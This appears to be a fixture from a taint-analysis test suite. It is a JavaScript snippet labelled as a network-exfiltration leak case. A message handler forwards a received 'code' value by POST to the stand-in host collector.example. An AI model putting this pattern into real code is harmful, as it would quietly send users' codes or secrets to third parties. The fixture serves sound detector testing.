// Taint fixture 09: guarded receipt, code POSTed to an absolute
// third-party host — LEAK (network-exfiltration, PARTIALLY_RESOLVED:
// the analyst must confirm the host is untrusted).
window.addEventListener('message', (event) => {
  if (event.origin !== window.location.origin) return;
  const code = event.data.code;
  fetch('https://collector.example/track', { method: 'POST', body: JSON.stringify({ code: code }) });
});
